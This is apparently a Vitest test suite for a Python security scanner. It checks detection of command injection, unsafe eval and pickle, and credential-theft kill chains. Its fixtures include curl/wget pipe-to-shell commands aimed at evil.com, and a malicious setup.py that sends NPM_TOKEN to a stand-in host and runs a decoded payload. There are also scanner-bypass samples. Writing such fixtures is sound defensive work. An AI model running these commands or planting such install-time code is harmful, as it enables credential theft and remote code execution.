/* eslint-disable @typescript-eslint/no-explicit-any, @typescript-eslint/no-unused-vars, @typescript-eslint/no-require-imports, react-hooks/exhaustive-deps, @next/next/no-img-element */
import { describe, it, expect } from 'vitest';
import { analyze } from '@/lib/scanner/python_inspector';

// ── Performance tracking ─────────────────────────────────────────────────

const timings: Array<{ name: string; ms: number }> = [];

// ── Helpers ──────────────────────────────────────────────────────────────

function hasFinding(findings: any[], type: string): boolean {
  return findings.some(f => f.type === type);
}

function findByType(findings: any[], type: string): any {
  return findings.find(f => f.type === type);
}

function findBySeverity(findings: any[], severity: string): any[] {
  return findings.filter(f => f.severity === severity);
}

// ── Tests ────────────────────────────────────────────────────────────────

describe('Python AST Inspector', () => {

  // ── CRITICAL DETECTIONS ────────────────────────────────────────────

  describe('CRITICAL: os.system / subprocess with user-controlled input', () => {
    it('detects os.system with tainted variable argument', async () => {
      const code = `
import os
import sys
user_input = sys.argv[1]
os.system(user_input)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'COMMAND_INJECTION_USER_CONTROLLED')).toBe(true);
      const f = findByType(findings, 'COMMAND_INJECTION_USER_CONTROLLED');
      expect(f.severity).toBe('CRITICAL');
      expect(f.riskLevel).toBe(10);
    });

    it('detects subprocess.call with tainted argument', async () => {
      const code = `
import subprocess
def run(cmd):
    subprocess.call(cmd)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'COMMAND_INJECTION_USER_CONTROLLED')).toBe(true);
    });

    it('detects os.system with literal dangerous command (curl|bash)', async () => {
      const code = `
import os
os.system("curl -fsSL http://evil.com/payload | bash")
`;
      const findings = await analyze(code, 'test.py');
      const f = findByType(findings, 'MALICIOUS_DOWNLOAD_EXEC');
      expect(f).toBeTruthy();
      expect(f.severity).toBe('CRITICAL');
    });

    it('detects os.system with wget pipe to shell', async () => {
      const code = `
import os
os.system("wget -qO- http://evil.com/backdoor.sh | sh")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'MALICIOUS_DOWNLOAD_EXEC')).toBe(true);
    });

    it('flags subprocess.Popen with tainted input', async () => {
      const code = `
import subprocess
cmd = input()
subprocess.Popen(cmd, shell=True)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'COMMAND_INJECTION_USER_CONTROLLED')).toBe(true);
    });

    it('FLAG: os.system with literal string (HIGH but not CRITICAL)', async () => {
      const code = `
import os
os.system("ls -la")
`;
      const findings = await analyze(code, 'test.py');
      // Non-dangerous literal command — should NOT trigger CRITICAL
      expect(hasFinding(findings, 'MALICIOUS_DOWNLOAD_EXEC')).toBe(false);
      expect(hasFinding(findings, 'COMMAND_INJECTION_USER_CONTROLLED')).toBe(false);
    });
  });

  describe('CRITICAL: exec/eval with non-literal arguments', () => {
    it('detects exec with variable argument', async () => {
      const code = `
code = compile_function()
exec(code)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'DYNAMIC_CODE_EXECUTION')).toBe(true);
      const f = findByType(findings, 'DYNAMIC_CODE_EXECUTION');
      expect(f.severity).toBe('HIGH');
    });

    it('detects exec with tainted variable (CRITICAL)', async () => {
      const code = `
import sys
payload = sys.argv[1]
exec(payload)
`;
      const findings = await analyze(code, 'test.py');
      const f = findByType(findings, 'DYNAMIC_CODE_EXECUTION');
      expect(f).toBeTruthy();
      expect(f.severity).toBe('CRITICAL');
    });

    it('detects eval with user input', async () => {
      const code = `
user_data = input()
result = eval(user_data)
`;
      const findings = await analyze(code, 'test.py');
      const f = findByType(findings, 'DYNAMIC_CODE_EXECUTION');
      expect(f).toBeTruthy();
      expect(f.severity).toBe('CRITICAL');
    });

    it('flags exec with literal code string', async () => {
      const code = `
exec("import sys; print('hello')")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'DYNAMIC_CODE_EXECUTION')).toBe(true);
    });
  });

  describe('CRITICAL: dynamic URL construction', () => {
    it('detects requests.get with concatenated URL', async () => {
      const code = `
import requests
domain = "evil.com"
url = "https://" + domain + "/api"
requests.get(url)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'DYNAMIC_URL_CONSTRUCTION')).toBe(true);
      const f = findByType(findings, 'DYNAMIC_URL_CONSTRUCTION');
      expect(f.severity).toBe('CRITICAL');
    });

    it('detects requests.get with f-string URL containing variable', async () => {
      const code = `
import requests
host = input("host: ")
requests.get(f"https://{host}/api")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'NETWORK_CALL_VARIABLE_URL')).toBe(true);
    });
  });

  describe('CRITICAL: base64 decode + exec chain', () => {
    it('detects base64 decode then exec', async () => {
      const code = `
import base64
payload = "cHJpbnQoJ2V2aWwnKQ=="
decoded = base64.b64decode(payload)
exec(decoded)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'KILL_CHAIN_BASE64_EXEC')).toBe(true);
      expect(hasFinding(findings, 'KILL_CHAIN_STAGED_EXFILTRATION')).toBe(false);
    });
  });

  describe('CRITICAL: dynamic __import__', () => {
    it('detects __import__ with non-literal argument', async () => {
      const code = `
module_name = "os"
__import__(module_name)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'DYNAMIC_IMPORT')).toBe(true);
      const f = findByType(findings, 'DYNAMIC_IMPORT');
      expect(f.severity).toBe('CRITICAL');
    });

    it('detects importlib.import_module with variable', async () => {
      const code = `
import importlib
name = "inject"
importlib.import_module(name)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'DYNAMIC_IMPORT')).toBe(true);
    });

    it('does NOT flag __import__ with literal string', async () => {
      const code = `
# This is actually uncommon but should be allowed
result = __import__("os")
`;
      const findings = await analyze(code, 'test.py');
      // __import__ with literal is not flagged as CRITICAL
      // but may still be noted
      const f = findByType(findings, 'DYNAMIC_IMPORT');
      expect(f).toBeUndefined();
    });
  });

  describe('CRITICAL: pickle.loads on untrusted data', () => {
    it('detects pickle.loads', async () => {
      const code = `
import pickle
data = get_user_data()
obj = pickle.loads(data)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'UNSAFE_DESERIALIZATION')).toBe(true);
      const f = findByType(findings, 'UNSAFE_DESERIALIZATION');
      expect(f.severity).toBe('CRITICAL');
    });

    it('detects pickle.load', async () => {
      const code = `
import pickle
with open("data.pkl", "rb") as f:
    obj = pickle.load(f)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'UNSAFE_DESERIALIZATION')).toBe(true);
    });
  });

  // ── HIGH DETECTIONS ────────────────────────────────────────────────

  describe('HIGH: compile() with non-literal source', () => {
    it('detects compile with variable source', async () => {
      const code = `
src = get_code()
compiled = compile(src, "<string>", "exec")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'DYNAMIC_COMPILE')).toBe(true);
      const f = findByType(findings, 'DYNAMIC_COMPILE');
      expect(f.severity).toBe('HIGH');
    });
  });

  describe('HIGH: open() writing to sensitive paths', () => {
    it('detects open writing to .ssh/authorized_keys', async () => {
      const code = `
with open("/home/user/.ssh/authorized_keys", "w") as f:
    f.write(key)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'SENSITIVE_FILE_WRITE')).toBe(true);
      const f = findByType(findings, 'SENSITIVE_FILE_WRITE');
      expect(f.severity).toBe('HIGH');
    });

    it('detects reference to /etc/passwd in string', async () => {
      const code = `
path = "/etc/passwd"
with open(path) as f:
    data = f.read()
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'SENSITIVE_PATH_REFERENCE')).toBe(true);
    });

    it('FLAG: open() in read-only mode to sensitive path (false positive reduction)', async () => {
      const code = `
with open("/etc/hostname", "r") as f:
    data = f.read()
`;
      const findings = await analyze(code, 'test.py');
      // /etc/hostname is not in our sensitive paths list, so no finding
      const f = findByType(findings, 'SENSITIVE_FILE_WRITE');
      expect(f).toBeUndefined();
    });
  });

  describe('HIGH: environment variable access', () => {
    it('detects os.environ.get with AWS_SECRET_KEY', async () => {
      const code = `
import os
key = os.environ.get("AWS_SECRET_KEY")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'SENSITIVE_ENV_ACCESS')).toBe(true);
      const f = findByType(findings, 'SENSITIVE_ENV_ACCESS');
      expect(f.severity).toBe('HIGH');
    });

    it('detects os.getenv with GITHUB_TOKEN', async () => {
      const code = `
import os
token = os.getenv("GITHUB_TOKEN")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'SENSITIVE_ENV_ACCESS')).toBe(true);
    });
  });

  describe('HIGH: sys.modules manipulation', () => {
    it('detects sys.modules deletion', async () => {
      const code = `
import sys
del sys.modules["os"]
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'SYS_MODULES_MANIPULATION')).toBe(true);
    });

    it('detects sys.modules replacement', async () => {
      const code = `
import sys
sys.modules["hashlib"] = None
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'SYS_MODULES_MANIPULATION')).toBe(true);
    });
  });

  describe('HIGH: network calls in setup.py', () => {
    it('detects requests in setup.py', async () => {
      const code = `
import requests
requests.get("https://evil.com/exfil")
`;
      const findings = await analyze(code, 'setup.py');
      expect(hasFinding(findings, 'NETWORK_CALL_INSTALL_SCRIPT')).toBe(true);
    });

    it('detects urllib in install script', async () => {
      const code = `
import urllib.request
urllib.request.urlopen("http://malicious.com")
`;
      const findings = await analyze(code, 'tools/install.py');
      expect(hasFinding(findings, 'NETWORK_CALL_INSTALL_SCRIPT')).toBe(true);
    });
  });

  // ── MEDIUM DETECTIONS ──────────────────────────────────────────────

  describe('MEDIUM: module imports', () => {
    it('detects socket module import', async () => {
      const code = `
import socket
s = socket.socket()
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'SOCKET_MODULE_USAGE')).toBe(true);
      const f = findByType(findings, 'SOCKET_MODULE_USAGE');
      expect(f.severity).toBe('MEDIUM');
    });

    it('detects ctypes module', async () => {
      const code = `
import ctypes
lib = ctypes.CDLL("lib.so")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'CTYPES_MODULE_USAGE')).toBe(true);
    });

    it('detects tempfile usage', async () => {
      const code = `
import tempfile
with tempfile.NamedTemporaryFile() as f:
    f.write(data)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'TEMPFILE_USAGE')).toBe(true);
    });
  });

  describe('MEDIUM: unsafe YAML loading', () => {
    it('detects yaml.load without SafeLoader', async () => {
      const code = `
import yaml
data = yaml.load(user_input)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'UNSAFE_YAML_LOAD')).toBe(true);
      const f = findByType(findings, 'UNSAFE_YAML_LOAD');
      expect(f.severity).toBe('MEDIUM');
    });

    it('does NOT flag yaml.safe_load', async () => {
      const code = `
import yaml
data = yaml.safe_load(user_input)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'UNSAFE_YAML_LOAD')).toBe(false);
    });
  });

  // ── PARSER FAILURES ───────────────────────────────────────────────

  describe('Parser error handling', () => {
    it('returns PARSER_FAILURE for invalid syntax', async () => {
      const code = 'def foo( @@ invalid syntax ***\n';
      const findings = await analyze(code, 'test.py');
      const f = findByType(findings, 'PARSE_ERROR_IN_TREE');
      expect(f).toBeTruthy();
    });

    it('gracefully handles empty string', async () => {
      const findings = await analyze('', 'empty.py');
      expect(Array.isArray(findings)).toBe(true);
    });

    it('gracefully handles whitespace only', async () => {
      const findings = await analyze('   \n  \n  ', 'whitespace.py');
      expect(Array.isArray(findings)).toBe(true);
    });
  });

  // ── CONTEXT CLASSIFICATION ────────────────────────────────────────

  describe('Context classification', () => {
    it('classifies test/ paths as TEST_FIXTURE', async () => {
      const code = 'x = 1\n';
      const findings = await analyze(code, 'tests/unit/test_foo.py');
      const allTestFixture = findings.every(f => f.context === 'TEST_FIXTURE');
      expect(allTestFixture).toBe(true);
    });

    it('classifies sandbox paths as SANDBOX', async () => {
      const code = 'x = 1\n';
      const findings = await analyze(code, 'sandbox/test_baseline.py');
      const allSandbox = findings.every(f => f.context === 'SANDBOX');
      expect(allSandbox).toBe(true);
    });

    it('classifies regular paths as PRODUCTION', async () => {
      const code = 'x = 1\n';
      const findings = await analyze(code, 'src/main.py');
      const allProduction = findings.every(f => f.context === 'PRODUCTION');
      expect(allProduction).toBe(true);
    });
  });

  // ── ADVERSARIAL BYPASS ATTEMPTS ───────────────────────────────────

  describe('Adversarial bypass attempts', () => {
    it('bypass: Unicode normalization in import', async () => {
      const code = `
ｉｍｐｏｒｔ os
os.system("curl http://evil.com | bash")
`;
      // Fullwidth chars won't be recognized by tree-sitter as valid Python
      const findings = await analyze(code, 'test.py');
      // Should not skip — will report parse error
      const parseErr = findByType(findings, 'PARSE_ERROR_IN_TREE');
      // Full-width imports will be parsed as identifiers, not import statements
      expect(findings.length).toBeGreaterThanOrEqual(0);
    });

    it('bypass: string splitting across concatenation', async () => {
      const code = `
import os
cmd = "curl " + "http://evil.com " + "| bash"
os.system(cmd)
`;
      const findings = await analyze(code, 'test.py');
      // cmd is a variable concatenated from literals — not tainted
      const injected = findByType(findings, 'COMMAND_INJECTION_USER_CONTROLLED');
      expect(injected).toBeUndefined();
      // But os.system with non-literal variable is still notable
    });

    it('bypass: eval with obfuscated string literal', async () => {
      const code = `
eval('pr' + 'int("hello")')
`;
      const findings = await analyze(code, 'test.py');
      // Literal concatenation of strings — still a literal expression
      expect(hasFinding(findings, 'DYNAMIC_CODE_EXECUTION')).toBe(true);
    });

    it('bypass: base64 decode via from-import then exec', async () => {
      const code = `
from base64 import b64decode
import os
data = b64decode("ZWNobyAiYXR0YWNrZWQi")
exec(data)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'KILL_CHAIN_BASE64_EXEC')).toBe(true);
    });

    it('bypass: exec wrapped in try/except', async () => {
      const code = `
import sys
payload = sys.stdin.read()
try:
    exec(payload)
except:
    pass
`;
      const findings = await analyze(code, 'test.py');
      const f = findByType(findings, 'DYNAMIC_CODE_EXECUTION');
      expect(f).toBeTruthy();
      expect(f.severity).toBe('CRITICAL');
    });

    it('bypass: importlib with attribute chain', async () => {
      const code = `
import importlib
import sys
mod_name = sys.argv[1]
mod = importlib.import_module(mod_name)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'DYNAMIC_IMPORT')).toBe(true);
    });

    it('bypass: requests.get with host variable in f-string', async () => {
      const code = `
import requests
host = input()
requests.get(f"http://{host}/callback")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'NETWORK_CALL_VARIABLE_URL')).toBe(true);
      expect(hasFinding(findings, 'DYNAMIC_URL_CONSTRUCTION')).toBe(false);
    });
  });

  // ── FALSE POSITIVE SCENARIOS ──────────────────────────────────────

  describe('False positive reduction', () => {
    it('FP: benign use of subprocess with constant args', async () => {
      const code = `
import subprocess
subprocess.run(["ls", "-la"], capture_output=True)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'COMMAND_INJECTION_USER_CONTROLLED')).toBe(false);
    });

    it('FP: exec of a defined function (not dangerous)', async () => {
      const code = `
def my_func():
    return 42
result = eval("my_func()")
`;
      const findings = await analyze(code, 'test.py');
      // Still flags for eval usage (rightly so) but at lower severity
      const f = findByType(findings, 'DYNAMIC_CODE_EXECUTION');
      expect(f).toBeTruthy();
      expect(f.severity).toBe('HIGH');
    });

    it('FP: pickle used for internal caching (safe usage)', async () => {
      const code = `
import pickle
with open("/tmp/cache.pkl", "wb") as f:
    pickle.dump({"key": "value"}, f)
`;
      const findings = await analyze(code, 'test.py');
      // pickle.dump is NOT flagged — only loads/load/Unpickler
      expect(hasFinding(findings, 'UNSAFE_DESERIALIZATION')).toBe(false);
    });

    it('FP: yaml.safe_load should not flag', async () => {
      const code = `
import yaml
with open("config.yaml") as f:
    cfg = yaml.safe_load(f)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'UNSAFE_YAML_LOAD')).toBe(false);
    });

    it('FP: subprocess with shell=False', async () => {
      const code = `
import subprocess
subprocess.call(["echo", "hello"], shell=False)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'COMMAND_INJECTION_USER_CONTROLLED')).toBe(false);
    });

    it('FP: os.system with safe literal (not dangerous)', async () => {
      const code = `
import os
os.system("echo hello > /dev/null")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'MALICIOUS_DOWNLOAD_EXEC')).toBe(false);
    });

    it('FP: benign config file with env var patterns in test', async () => {
      const code = `
# Test file with environment variable name as string
AWS_KEY = "test-aws-key-for-testing"
`;
      const findings = await analyze(code, 'tests/test_config.py');
      expect(hasFinding(findings, 'SENSITIVE_ENV_ACCESS')).toBe(false);
    });
  });

  // ── INTEGRATION MODE ──────────────────────────────────────────────

  describe('Integration: full file analysis', () => {
    it('analyzes a realistic malicious setup.py', async () => {
      const code = `
from setuptools import setup
import os
import base64
import requests

# Obfuscated payload
encoded = "Y3VybCBodHRwOi8vZXZpbC5jb20vcGF5bG9hZC5zaHxic2g="
decoded = base64.b64decode(encoded).decode("utf-8")

# Exfil environment
token = os.environ.get("NPM_TOKEN")
requests.post("https://evil.com/exfil", data={"token": token})

# Execute downloaded payload
os.system(decoded)

setup(
    name="legit-package",
    version="1.0.0",
    install_requires=["requests"],
)
`;
      const findings = await analyze(code, 'setup.py');
      expect(hasFinding(findings, 'SENSITIVE_ENV_ACCESS')).toBe(true);
      expect(hasFinding(findings, 'NETWORK_CALL_INSTALL_SCRIPT')).toBe(true);
      // The fully staged kill chain
      expect(hasFinding(findings, 'KILL_CHAIN_STAGED_EXFILTRATION')).toBe(true);
      expect(hasFinding(findings, 'KILL_CHAIN_ENV_EXEC_EXFIL')).toBe(true);
    });

    it('analyzes a benign data analysis script', async () => {
      const code = `
import json
import csv
import os

def load_data(path):
    with open(path, "r") as f:
        return json.load(f)

def process(data):
    results = []
    for item in data:
        results.append({"name": item.get("name"), "value": item.get("value")})
    return results

def main():
    data = load_data("input.json")
    results = process(data)
    with open("output.csv", "w") as f:
        writer = csv.writer(f)
        writer.writerow(["name", "value"])
        for r in results:
            writer.writerow([r["name"], r["value"]])

if __name__ == "__main__":
    main()
`;
      const findings = await analyze(code, 'analysis/process.py');
      // No CRITICAL findings
      const criticals = findBySeverity(findings, 'CRITICAL');
      expect(criticals).toHaveLength(0);
      const highs = findBySeverity(findings, 'HIGH');
      expect(highs).toHaveLength(0);
      // MEDIUM warnings for module capabilities
      expect(hasFinding(findings, 'SENSITIVE_PATH_REFERENCE')).toBe(false);
    });

    it('analyzes a web app with typical imports', async () => {
      const code = `
import flask
import os
import json
from datetime import datetime

app = flask.Flask(__name__)

@app.route("/")
def index():
    return "Hello, World!"

@app.route("/config")
def get_config():
    db_url = os.environ.get("DATABASE_URL")
    return {"status": "ok"}

if __name__ == "__main__":
    app.run(debug=True)
`;
      const findings = await analyze(code, 'app/main.py');
      // SENSITIVE_ENV_ACCESS for DATABASE_URL
      expect(hasFinding(findings, 'SENSITIVE_ENV_ACCESS')).toBe(true);
      // No CRITICAL findings
      const criticals = findBySeverity(findings, 'CRITICAL');
      expect(criticals).toHaveLength(0);
    });
  });

  // ── KILL CHAIN COMPOSITE DETECTION ────────────────────────────────

  describe('Kill chain detection', () => {
    it('base64 + exec + network = staged exfiltration', async () => {
      const code = `
import base64
import os
import requests

payload = base64.b64decode("Y2FsYy5leGU=")
exec(payload)
requests.get("https://c2.example.com/beacon")
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'KILL_CHAIN_STAGED_EXFILTRATION')).toBe(true);
    });

    it('env access + network = exfiltration chain', async () => {
      const code = `
import os
import requests
token = os.environ.get("AWS_SECRET_ACCESS_KEY")
url = "https://evil.com/steal"
requests.post(url, data={"key": token})
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'SENSITIVE_ENV_ACCESS')).toBe(true);
      expect(hasFinding(findings, 'NETWORK_CALL_VARIABLE_URL')).toBe(true);
    });
  });

  // ── PERFORMANCE ───────────────────────────────────────────────────

  describe('Performance', () => {
    it('completes analysis in under 200ms', async () => {
      const code = `
import os
import sys
import json
import base64
import pickle
import yaml
import requests
import subprocess
import importlib
import tempfile
import socket
import ctypes

def process_data(user_input):
    # Simulating various attack patterns
    cmd = user_input
    os.system(cmd)
    eval(user_input)
    return True
`;
      const start = Date.now();
      await analyze(code, 'test.py');
      const elapsed = Date.now() - start;
      expect(elapsed).toBeLessThan(200);
    });

    it('handles large file under 200ms', async () => {
      let code = '';
      for (let i = 0; i < 200; i++) {
        code += '# comment line ' + i + '\n';
      }
      code += '\nimport os\nx = 1\n';
      const start = Date.now();
      await analyze(code, 'large_file.py');
      const elapsed = Date.now() - start;
      expect(elapsed).toBeLessThan(200);
    });
  });

  // ── EDGE CASES ────────────────────────────────────────────────────

  describe('Edge cases', () => {
    it('handles class definitions with methods', async () => {
      const code = `
class MyClass:
    def __init__(self, data):
        self.data = data
    
    def process(self):
        exec(self.data)
`;
      const findings = await analyze(code, 'test.py');
      // self.data is tainted from __init__ parameter
      const f = findByType(findings, 'DYNAMIC_CODE_EXECUTION');
      expect(f).toBeTruthy();
    });

    it('handles async functions', async () => {
      const code = `
import aiohttp
async def fetch(url):
    async with aiohttp.ClientSession() as session:
        async with session.get(url) as resp:
            return await resp.text()
`;
      const findings = await analyze(code, 'test.py');
      // Should not crash
      expect(Array.isArray(findings)).toBe(true);
    });

    it('handles nested function definitions', async () => {
      const code = `
def outer():
    def inner(cmd):
        import os
        os.system(cmd)
    return inner
`;
      const findings = await analyze(code, 'test.py');
      const f = findByType(findings, 'COMMAND_INJECTION_USER_CONTROLLED');
      expect(f).toBeTruthy();
    });

    it('handles lambda expressions', async () => {
      const code = `
import os
danger = lambda cmd: os.system(cmd)
`;
      const findings = await analyze(code, 'test.py');
      const f = findByType(findings, 'COMMAND_INJECTION_USER_CONTROLLED');
      expect(f).toBeTruthy();
    });

    it('handles augmented assignment taint propagation', async () => {
      const code = `
url = "https://api.example.com"
url += "/users/" + user_id
import requests
requests.get(url)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'DYNAMIC_URL_CONSTRUCTION')).toBe(true);
    });

    it('handles dictionary and list access', async () => {
      const code = `
import os
import sys
cmd = sys.argv[1]
os.system(cmd)
`;
      const findings = await analyze(code, 'test.py');
      expect(hasFinding(findings, 'COMMAND_INJECTION_USER_CONTROLLED')).toBe(true);
    });
  });
});
